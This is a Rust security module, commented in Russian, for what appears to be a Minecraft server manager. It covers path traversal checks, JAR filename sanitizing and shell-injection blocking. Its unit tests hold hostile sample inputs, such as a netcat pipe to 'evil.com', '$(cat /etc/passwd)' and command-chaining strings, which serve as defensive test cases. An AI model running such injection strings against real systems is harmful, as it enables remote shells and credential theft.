//! Модуль безопасности и песочницы (Security Sandbox)
//!
//! Предоставляет функции валидации путей, санитизации имен JAR-файлов,
//! предотвращения Path Traversal, защиты системных директорий Windows и
//! блокировки шелл-инъекций.

use std::fmt;
use std::path::{Component, Path, PathBuf, Prefix};

/// Ошибки безопасности при проверке путей, файлов и команд.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum SecurityError {
    /// Обнаружена попытка выхода за пределы директории (Path Traversal / `..`)
    PathTraversal(String),
    /// Обращение к системной директории Windows запрещено
    SystemDirectoryForbidden(String),
    /// Обращение к корню диска без указания подпапки запрещено
    DriveRootForbidden(String),
    /// Сетевые UNC-пути запрещены
    UncPathForbidden(String),
    /// Недопустимое или опасное имя JAR-файла
    InvalidJarName(String),
    /// Обнаружены опасные шелл-метасимволы (инъекция команд)
    CommandInjectionDetected(String),
    /// Некорректный или не-Unicode путь
    InvalidPath(String),
}

impl fmt::Display for SecurityError {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        match self {
            SecurityError::PathTraversal(p) => {
                write!(f, "Защита от Path Traversal: обнаружен недопустимый переход в пути: '{p}'")
            }
            SecurityError::SystemDirectoryForbidden(p) => {
                write!(f, "Доступ к системной директории Windows запрещен: '{p}'")
            }
            SecurityError::DriveRootForbidden(p) => {
                write!(f, "Обращение к корню диска без указания рабочей поддиректории запрещено: '{p}'")
            }
            SecurityError::UncPathForbidden(p) => {
                write!(f, "Сетевые UNC-пути запрещены политикой безопасности: '{p}'")
            }
            SecurityError::InvalidJarName(name) => {
                write!(f, "Недопустимое или зарезервированное имя JAR-файла: '{name}'")
            }
            SecurityError::CommandInjectionDetected(cmd) => {
                write!(f, "Обнаружена попытка инъекции команд shell: '{cmd}'")
            }
            SecurityError::InvalidPath(msg) => {
                write!(f, "Некорректный путь: {msg}")
            }
        }
    }
}

impl std::error::Error for SecurityError {}

/// Зарезервированные имена устройств MS-DOS/Windows
const RESERVED_DOS_NAMES: &[&str] = &[
    "CON", "PRN", "AUX", "NUL",
    "COM1", "COM2", "COM3", "COM4", "COM5", "COM6", "COM7", "COM8", "COM9",
    "LPT1", "LPT2", "LPT3", "LPT4", "LPT5", "LPT6", "LPT7", "LPT8", "LPT9",
];

/// Символы, запрещенные в именах файлов Windows
const FORBIDDEN_FILE_CHARS: &[char] = &['<', '>', ':', '"', '/', '\\', '|', '?', '*'];

/// Шелл-метасимволы, запрещенные для предотвращения Command Injection
const FORBIDDEN_SHELL_CHARS: &[char] = &[
    '&', ';', '|', '`', '$', '>', '<', '(', ')', '!', '\n', '\r', '\0',
];

/// Нормализует путь без вызова реальной файловой системы (не использует `canonicalize`,
/// что защищает от symlink-атак и работы с еще не созданными файлами),
/// проверяет отсутствие `..` и UNC-путей.
pub fn normalize_and_validate_path(path: &Path) -> Result<PathBuf, SecurityError> {
    let path_str = path.to_str().ok_or_else(|| {
        SecurityError::InvalidPath("Путь содержит невалидные UTF-8 символы".to_string())
    })?;

    // 1. Проверка на UNC-пути
    if is_unc_path(path, path_str) {
        return Err(SecurityError::UncPathForbidden(path_str.to_string()));
    }

    // 2. Проверка компонентов пути на Path Traversal
    let mut normalized = PathBuf::new();
    let mut normal_components_count = 0;

    for component in path.components() {
        match component {
            Component::Prefix(prefix) => {
                match prefix.kind() {
                    Prefix::UNC(..) | Prefix::VerbatimUNC(..) => {
                        return Err(SecurityError::UncPathForbidden(path_str.to_string()));
                    }
                    _ => {
                        normalized.push(component.as_os_str());
                    }
                }
            }
            Component::RootDir => {
                normalized.push(component.as_os_str());
            }
            Component::CurDir => {
                // Пропускаем текущую директорию '.'
            }
            Component::ParentDir => {
                // Строгий запрет '..' во избежание Path Traversal
                return Err(SecurityError::PathTraversal(path_str.to_string()));
            }
            Component::Normal(c) => {
                normal_components_count += 1;
                normalized.push(c);
            }
        }
    }

    // 3. Проверка на обращение к голому корню диска
    if normal_components_count == 0 {
        return Err(SecurityError::DriveRootForbidden(path_str.to_string()));
    }

    // 4. Проверка на системные директории Windows
    validate_not_windows_system_dir(&normalized)?;

    Ok(normalized)
}

/// Проверяет, является ли путь сетевым UNC-путем
fn is_unc_path(path: &Path, path_str: &str) -> bool {
    // Проверка префикса пути
    for component in path.components() {
        if let Component::Prefix(p) = component {
            match p.kind() {
                Prefix::UNC(..) | Prefix::VerbatimUNC(..) => return true,
                // Обычный verbatim-диск (\\?\C:\...) НЕ является UNC-путём
                Prefix::VerbatimDisk(..) | Prefix::Disk(..) => return false,
                _ => {}
            }
        }
    }

    // Текстовая проверка начала пути
    let trimmed = path_str.trim_start();
    let lower = trimmed.to_ascii_lowercase();
    if lower.starts_with(r"\\?\unc\") || lower.starts_with(r"\??\unc\") {
        return true;
    }
    if lower.starts_with(r"\\?\") {
        // Не UNC, если сразу после \\?\ идёт буква диска (например \\?\C:\)
        let bytes = trimmed.as_bytes();
        if bytes.len() >= 6 && bytes[4].is_ascii_alphabetic() && bytes[5] == b':' {
            return false;
        }
        return true;
    }
    trimmed.starts_with(r"\\") || trimmed.starts_with("//")
}

/// Проверяет, что путь не ведет в системные каталоги Windows
pub fn validate_not_windows_system_dir(path: &Path) -> Result<(), SecurityError> {
    let clean_str = path.to_string_lossy().to_ascii_lowercase().replace('/', "\\");

    // Запрещенные префиксы системных директорий
    let forbidden_prefixes = [
        "c:\\windows",
        "c:\\program files",
        "c:\\program files (x86)",
        "c:\\programdata",
        "c:\\system volume information",
        "c:\\$recycle.bin",
        "\\windows",
        "\\system32",
    ];

    for prefix in &forbidden_prefixes {
        if clean_str.starts_with(prefix) {
            // Разрешено только если это не сам префикс и не его подпапка
            if clean_str.len() == prefix.len()
                || clean_str.chars().nth(prefix.len()) == Some('\\')
            {
                return Err(SecurityError::SystemDirectoryForbidden(
                    path.to_string_lossy().to_string(),
                ));
            }
        }
    }

    // Дополнительная проверка на системные папки на любом диске
    let forbidden_folder_names = [
        "windows",
        "system32",
        "syswow64",
        "program files",
        "program files (x86)",
        "programdata",
    ];

    let components: Vec<_> = path
        .components()
        .filter_map(|c| match c {
            Component::Normal(s) => s.to_str().map(|s| s.to_ascii_lowercase()),
            _ => None,
        })
        .collect();

    // Если первый компонент после корня диска совпадает с системным
    if let Some(first_dir) = components.first() {
        if forbidden_folder_names.contains(&first_dir.as_str()) {
            return Err(SecurityError::SystemDirectoryForbidden(
                path.to_string_lossy().to_string(),
            ));
        }
    }

    Ok(())
}

fn path_starts_with_case_aware(target: &Path, base: &Path) -> bool {
    #[cfg(windows)]
    {
        let norm_target = PathBuf::from(
            target
                .to_string_lossy()
                .replace('/', "\\")
                .to_ascii_lowercase(),
        );
        let norm_base = PathBuf::from(
            base.to_string_lossy()
                .replace('/', "\\")
                .to_ascii_lowercase(),
        );
        norm_target.starts_with(&norm_base)
    }
    #[cfg(not(windows))]
    {
        target.starts_with(base)
    }
}

/// Проверяет и валидирует путь, гарантируя, что он находится внутри разрешенной базовой директории
pub fn validate_path_within_base(base_dir: &Path, target_path: &Path) -> Result<PathBuf, SecurityError> {
    let normalized_base = normalize_and_validate_path(base_dir)?;
    let normalized_target = if target_path.is_absolute() {
        normalize_and_validate_path(target_path)?
    } else {
        normalize_and_validate_path(&normalized_base.join(target_path))?
    };

    if !path_starts_with_case_aware(&normalized_target, &normalized_base) {
        return Err(SecurityError::PathTraversal(
            target_path.to_string_lossy().to_string(),
        ));
    }

    // Если базовая директория существует на диске, дополнительно проверяем через canonicalize()
    // для защиты от симлинков и junction-точек.
    if let Ok(canon_base) = std::fs::canonicalize(&normalized_base) {
        if normalized_target.exists() {
            let canon_target = std::fs::canonicalize(&normalized_target).map_err(|_| {
                SecurityError::PathTraversal(target_path.to_string_lossy().to_string())
            })?;
            if !canon_target.starts_with(&canon_base) {
                return Err(SecurityError::PathTraversal(
                    target_path.to_string_lossy().to_string(),
                ));
            }
        } else {
            let mut ancestor = normalized_target.parent();
            while let Some(dir) = ancestor {
                if dir.exists() {
                    let canon_ancestor = std::fs::canonicalize(dir).map_err(|_| {
                        SecurityError::PathTraversal(target_path.to_string_lossy().to_string())
                    })?;
                    if path_starts_with_case_aware(dir, &normalized_base)
                        && !canon_ancestor.starts_with(&canon_base)
                    {
                        return Err(SecurityError::PathTraversal(
                            target_path.to_string_lossy().to_string(),
                        ));
                    }
                    break;
                }
                ancestor = dir.parent();
            }
        }
    }

    Ok(normalized_target)
}

/// Снимает Windows verbatim префикс `\\?\` для обычных путей дисков (`\\?\C:\...`),
/// но НЕ снимает `\\?\UNC\...` (чтобы сетевые пути оставались распознаваемыми и блокировались).
fn strip_verbatim_disk_prefix(path: &Path) -> PathBuf {
    let mut components = path.components();
    if let Some(Component::Prefix(prefix)) = components.next() {
        if let Prefix::VerbatimDisk(drive) = prefix.kind() {
            let mut clean = PathBuf::from(format!("{}:", drive as char));
            for c in components {
                clean.push(c.as_os_str());
            }
            return clean;
        }
    }
    path.to_path_buf()
}

/// Валидация абсолютного пути импорта сервера с защитой от Path Traversal,
/// symlink/junction-обходов и системных каталогов Windows.
pub fn validate_server_import_path(target_path: &str) -> Result<String, SecurityError> {
    let trimmed = target_path.trim();
    if trimmed.is_empty() {
        return Err(SecurityError::InvalidPath("Путь не может быть пустым".to_string()));
    }

    let path = Path::new(trimmed);
    if !path.is_absolute() {
        return Err(SecurityError::InvalidPath(format!(
            "Путь импорта должен быть абсолютным: '{trimmed}'"
        )));
    }

    let normalized = normalize_and_validate_path(path)?;

    if !normalized.exists() {
        return Err(SecurityError::InvalidPath(format!(
            "Указанная директория не существует: '{}'",
            normalized.display()
        )));
    }

    if !normalized.is_dir() {
        return Err(SecurityError::InvalidPath(format!(
            "Указанный путь не является директорией: '{}'",
            normalized.display()
        )));
    }

    let canonical_raw = std::fs::canonicalize(&normalized).map_err(|e| {
        SecurityError::InvalidPath(format!(
            "Не удалось канонизировать путь '{}': {e}",
            normalized.display()
        ))
    })?;

    // Блокируем symlink/junction, ведущие на UNC-шару
    let canonical_raw_str = canonical_raw.to_string_lossy();
    if is_unc_path(&canonical_raw, &canonical_raw_str) {
        return Err(SecurityError::UncPathForbidden(canonical_raw_str.to_string()));
    }

    let canonical_clean = strip_verbatim_disk_prefix(&canonical_raw);
    let canonical_validated = normalize_and_validate_path(&canonical_clean)?;

    Ok(canonical_validated.to_string_lossy().to_string())
}

/// Санитизирует и валидирует имя JAR-файла
///
/// Требования:
/// - Расширение строго `.jar` (регистронезависимо)
/// - Отсутствие запрещенных символов Windows `< > : " / \ | ? *` и управляющих символов ASCII
/// - Запрет DOS-имен (CON, PRN, AUX, NUL, COM1-9, LPT1-9)
/// - Запрет завершающих точек и пробелов
/// - Длина имени от 5 до 255 символов (минимум `x.jar`)
pub fn validate_jar_filename(filename: &str) -> Result<&str, SecurityError> {
    let trimmed = filename.trim();

    if trimmed.is_empty() {
        return Err(SecurityError::InvalidJarName("Имя файла не может быть пустым".to_string()));
    }

    if trimmed.chars().count() > 255 {
        return Err(SecurityError::InvalidJarName("Имя файла превышает лимит в 255 символов".to_string()));
    }

    // Проверка расширения .jar
    if !trimmed.to_ascii_lowercase().ends_with(".jar") {
        return Err(SecurityError::InvalidJarName("Файл должен иметь расширение .jar".to_string()));
    }

    // Проверка на запрещенные завершающие символы перед проверкой расширения
    if trimmed.ends_with(' ') || trimmed.ends_with('.') {
        return Err(SecurityError::InvalidJarName(
            "Имя файла не может заканчиваться на пробел или точку".to_string(),
        ));
    }

    // Проверка на запрещенные символы и управляющие байты
    for ch in trimmed.chars() {
        if FORBIDDEN_FILE_CHARS.contains(&ch) || (ch as u32) <= 0x1F || (ch as u32) == 0x7F {
            return Err(SecurityError::InvalidJarName(format!(
                "Имя файла содержит запрещенный символ: '{ch}'"
            )));
        }
    }

    // Получаем базовое имя без расширения (.jar)
    let stem = &trimmed[..trimmed.len() - 4];
    let stem_upper = stem.to_ascii_uppercase();

    // Проверка зарезервированных DOS имен
    for reserved in RESERVED_DOS_NAMES {
        if stem_upper == *reserved || stem_upper.starts_with(&format!("{reserved}.")) {
            return Err(SecurityError::InvalidJarName(format!(
                "Имя файла использует зарезервированное имя DOS/Windows: '{reserved}'"
            )));
        }
    }

    if stem.is_empty() {
        return Err(SecurityError::InvalidJarName(
            "Имя JAR-файла не может состоять только из расширения .jar".to_string(),
        ));
    }

    Ok(trimmed)
}

/// Очищает произвольное имя JAR-файла от путей и запрещенных символов
pub fn sanitize_jar_filename(filename: &str) -> Result<String, SecurityError> {
    let trimmed = filename.trim();
    // Разделяем как по '/', так и по '\' для кроссплатформенной защиты от путей
    let last_segment = trimmed
        .rsplit(['/', '\\'])
        .next()
        .unwrap_or("");
    let base_name = Path::new(last_segment)
        .file_name()
        .and_then(|n| n.to_str())
        .ok_or_else(|| SecurityError::InvalidJarName("Имя файла не может быть пустым".to_string()))?;

    let mut safe: String = base_name
        .chars()
        .map(|c| {
            if FORBIDDEN_FILE_CHARS.contains(&c) || (c as u32) <= 0x1F || (c as u32) == 0x7F {
                '_'
            } else {
                c
            }
        })
        .collect();

    safe = safe.trim_matches(|c| c == ' ' || c == '.').to_string();
    if safe.is_empty() {
        return Err(SecurityError::InvalidJarName("Имя файла не может быть пустым".to_string()));
    }
    if !safe.to_ascii_lowercase().ends_with(".jar") {
        safe.push_str(".jar");
    }

    // Очистка зарезервированных DOS-имён и усечение до 255 символов (UTF-8 safe)
    let stem_len = safe.len() - 4;
    let mut stem = safe[..stem_len].to_string();
    let stem_upper = stem.to_ascii_uppercase();
    let is_reserved = RESERVED_DOS_NAMES
        .iter()
        .any(|reserved| stem_upper == *reserved || stem_upper.starts_with(&format!("{reserved}.")));
    if is_reserved {
        stem.insert(0, '_');
    }
    if stem.chars().count() > 251 {
        stem = stem.chars().take(251).collect();
        stem = stem.trim_end_matches(|c| c == ' ' || c == '.').to_string();
    }
    if stem.is_empty() {
        return Err(SecurityError::InvalidJarName("Имя файла не может быть пустым".to_string()));
    }
    safe = format!("{stem}.jar");

    validate_jar_filename(&safe)?;
    Ok(safe)
}

/// Проверяет отдельный аргумент или токен команды на инъекции shell метасимволов
pub fn validate_command_token<S: AsRef<str>>(token: S) -> Result<S, SecurityError> {
    let s = token.as_ref();

    for ch in s.chars() {
        if FORBIDDEN_SHELL_CHARS.contains(&ch) {
            return Err(SecurityError::CommandInjectionDetected(format!(
                "Обнаружен запрещенный шелл-метасимвол '{ch}' в аргументе: '{s}'"
            )));
        }
    }

    Ok(token)
}

/// Проверяет список аргументов команды на отсутствие шелл-инъекций
pub fn validate_command_args<I, S>(args: I) -> Result<Vec<S>, SecurityError>
where
    I: IntoIterator<Item = S>,
    S: AsRef<str>,
{
    let mut validated = Vec::new();
    for arg in args {
        validate_command_token(arg.as_ref())?;
        validated.push(arg);
    }
    Ok(validated)
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::path::Path;

    #[test]
    fn test_path_traversal_detection() {
        let bad_path = Path::new("server/plugins/../../windows/system32");
        assert!(matches!(
            normalize_and_validate_path(bad_path),
            Err(SecurityError::PathTraversal(_))
        ));

        let dot_dot_simple = Path::new("..\\passwords.txt");
        assert!(matches!(
            normalize_and_validate_path(dot_dot_simple),
            Err(SecurityError::PathTraversal(_))
        ));
    }

    #[test]
    fn test_drive_root_forbidden() {
        assert!(matches!(
            normalize_and_validate_path(Path::new("C:\\")),
            Err(SecurityError::DriveRootForbidden(_))
        ));
        assert!(matches!(
            normalize_and_validate_path(Path::new("D:")),
            Err(SecurityError::DriveRootForbidden(_))
        ));
        assert!(matches!(
            normalize_and_validate_path(Path::new("/")),
            Err(SecurityError::DriveRootForbidden(_))
        ));
    }

    #[test]
    fn test_unc_paths_forbidden() {
        assert!(matches!(
            normalize_and_validate_path(Path::new(r"\\192.168.1.1\share\payload.jar")),
            Err(SecurityError::UncPathForbidden(_))
        ));
        assert!(matches!(
            normalize_and_validate_path(Path::new("//remote/folder/test")),
            Err(SecurityError::UncPathForbidden(_))
        ));
        assert!(matches!(
            normalize_and_validate_path(Path::new(r"\\?\UNC\server\share")),
            Err(SecurityError::UncPathForbidden(_))
        ));
    }

    #[test]
    fn test_windows_system_directories() {
        let win_path = Path::new(r"C:\Windows\System32\cmd.exe");
        assert!(matches!(
            normalize_and_validate_path(win_path),
            Err(SecurityError::SystemDirectoryForbidden(_))
        ));

        let prog_files = Path::new(r"C:\Program Files\Common Files");
        assert!(matches!(
            normalize_and_validate_path(prog_files),
            Err(SecurityError::SystemDirectoryForbidden(_))
        ));

        let prog_data = Path::new(r"C:\ProgramData\secret");
        assert!(matches!(
            normalize_and_validate_path(prog_data),
            Err(SecurityError::SystemDirectoryForbidden(_))
        ));

        let mixed_case = Path::new(r"c:\wInDoWs\explorer.exe");
        assert!(matches!(
            normalize_and_validate_path(mixed_case),
            Err(SecurityError::SystemDirectoryForbidden(_))
        ));
    }

    #[test]
    fn test_valid_paths() {
        let valid_relative = Path::new("servers/survival/plugins");
        assert!(normalize_and_validate_path(valid_relative).is_ok());

        let valid_abs = Path::new(r"F:\MinecraftServers\Paper-1.20\server.jar");
        assert!(normalize_and_validate_path(valid_abs).is_ok());
    }

    #[test]
    fn test_validate_path_within_base() {
        let base = Path::new("F:\\Servers\\Instance1");
        let valid_child = Path::new("F:\\Servers\\Instance1\\plugins\\plugin.jar");
        assert!(validate_path_within_base(base, valid_child).is_ok());

        let escaped = Path::new("F:\\Servers\\Instance2\\evil.jar");
        assert!(matches!(
            validate_path_within_base(base, escaped),
            Err(SecurityError::PathTraversal(_))
        ));

        let prefix_collision = Path::new("F:\\Servers\\Instance10\\evil.jar");
        assert!(matches!(
            validate_path_within_base(base, prefix_collision),
            Err(SecurityError::PathTraversal(_))
        ));
    }

    #[test]
    fn test_sanitize_jar_filename_strips_directories() {
        assert_eq!(sanitize_jar_filename("../../evil/plugin.jar").unwrap(), "plugin.jar");
        assert_eq!(sanitize_jar_filename(r"C:\Temp\my-mod.jar").unwrap(), "my-mod.jar");
        assert!(matches!(sanitize_jar_filename(".."), Err(SecurityError::InvalidJarName(_))));
    }

    #[test]
    fn test_valid_jar_filenames() {
        assert_eq!(validate_jar_filename("paper-1.20.4-496.jar").unwrap(), "paper-1.20.4-496.jar");
        assert_eq!(validate_jar_filename("EssentialsX-2.20.1.jar").unwrap(), "EssentialsX-2.20.1.jar");
        assert_eq!(validate_jar_filename("my_plugin.v2.JAR").unwrap(), "my_plugin.v2.JAR");
    }

    #[test]
    fn test_invalid_jar_filenames() {
        // Неверное расширение
        assert!(matches!(
            validate_jar_filename("malware.exe"),
            Err(SecurityError::InvalidJarName(_))
        ));
        assert!(matches!(
            validate_jar_filename("server.jar.zip"),
            Err(SecurityError::InvalidJarName(_))
        ));

        // Только расширение
        assert!(matches!(
            validate_jar_filename(".jar"),
            Err(SecurityError::InvalidJarName(_))
        ));

        // Запрещенные символы
        assert!(matches!(
            validate_jar_filename("bad<name>.jar"),
            Err(SecurityError::InvalidJarName(_))
        ));
        assert!(matches!(
            validate_jar_filename("bad:name.jar"),
            Err(SecurityError::InvalidJarName(_))
        ));
        assert!(matches!(
            validate_jar_filename("dir/name.jar"),
            Err(SecurityError::InvalidJarName(_))
        ));
        assert!(matches!(
            validate_jar_filename("pipe|name.jar"),
            Err(SecurityError::InvalidJarName(_))
        ));
    }

    #[test]
    fn test_dos_reserved_jar_names() {
        assert!(matches!(
            validate_jar_filename("con.jar"),
            Err(SecurityError::InvalidJarName(_))
        ));
        assert!(matches!(
            validate_jar_filename("PRN.JAR"),
            Err(SecurityError::InvalidJarName(_))
        ));
        assert!(matches!(
            validate_jar_filename("aux.jar"),
            Err(SecurityError::InvalidJarName(_))
        ));
        assert!(matches!(
            validate_jar_filename("NUL.jar"),
            Err(SecurityError::InvalidJarName(_))
        ));
        assert!(matches!(
            validate_jar_filename("com1.jar"),
            Err(SecurityError::InvalidJarName(_))
        ));
        assert!(matches!(
            validate_jar_filename("lpt9.jar"),
            Err(SecurityError::InvalidJarName(_))
        ));
        assert!(matches!(
            validate_jar_filename("CON.patch.jar"),
            Err(SecurityError::InvalidJarName(_))
        ));
    }

    #[test]
    fn test_shell_injection_detection() {
        assert!(validate_command_token("-Xmx4G").is_ok());
        assert!(validate_command_token("server.jar").is_ok());
        assert!(validate_command_token("nogui").is_ok());

        assert!(matches!(
            validate_command_token("server.jar; calc.exe"),
            Err(SecurityError::CommandInjectionDetected(_))
        ));
        assert!(matches!(
            validate_command_token("server.jar && whoami"),
            Err(SecurityError::CommandInjectionDetected(_))
        ));
        assert!(matches!(
            validate_command_token("server.jar | nc evil.com 1337"),
            Err(SecurityError::CommandInjectionDetected(_))
        ));
        assert!(matches!(
            validate_command_token("$(cat /etc/passwd)"),
            Err(SecurityError::CommandInjectionDetected(_))
        ));
        assert!(matches!(
            validate_command_token("`id`"),
            Err(SecurityError::CommandInjectionDetected(_))
        ));
        assert!(matches!(
            validate_command_token("test > out.txt"),
            Err(SecurityError::CommandInjectionDetected(_))
        ));
    }

    #[test]
    fn test_command_args_list_validation() {
        let safe_args = vec!["-Xms2G", "-Xmx4G", "-jar", "paper.jar", "--nogui"];
        assert!(validate_command_args(safe_args).is_ok());

        let unsafe_args = vec!["-Xmx4G", "-jar", "paper.jar & notepad.exe"];
        assert!(matches!(
            validate_command_args(unsafe_args),
            Err(SecurityError::CommandInjectionDetected(_))
        ));
    }

    #[test]
    fn test_validate_server_import_path_strict() {
        // Относительный путь должен отклоняться
        assert!(matches!(
            validate_server_import_path("servers/survival"),
            Err(SecurityError::InvalidPath(_))
        ));
        // Несуществующий абсолютный путь должен отклоняться
        assert!(matches!(
            validate_server_import_path(r"G:\definitely_nonexistent_craftsphere_dir_12345"),
            Err(SecurityError::InvalidPath(_))
        ));
        // Реальная директория должна проходить и возвращать канонический путь
        let tmp = std::env::temp_dir().join(format!("cs_sec_test_{}", std::process::id()));
        let _ = std::fs::create_dir_all(&tmp);
        let validated = validate_server_import_path(tmp.to_str().unwrap());
        let file_path = tmp.join("test.txt");
        std::fs::write(&file_path, "x").unwrap();
        let file_res = validate_server_import_path(file_path.to_str().unwrap());
        let _ = std::fs::remove_dir_all(&tmp);
        assert!(validated.is_ok());
        assert!(matches!(file_res, Err(SecurityError::InvalidPath(_))));
    }

    #[test]
    fn test_sanitize_jar_handles_reserved_and_long_names() {
        assert_eq!(sanitize_jar_filename("CON.jar").unwrap(), "_CON.jar");
        let long_name = format!("{}.jar", "a".repeat(300));
        let sanitized = sanitize_jar_filename(&long_name).unwrap();
        assert!(sanitized.chars().count() <= 255);
        assert!(sanitized.ends_with(".jar"));
    }
}
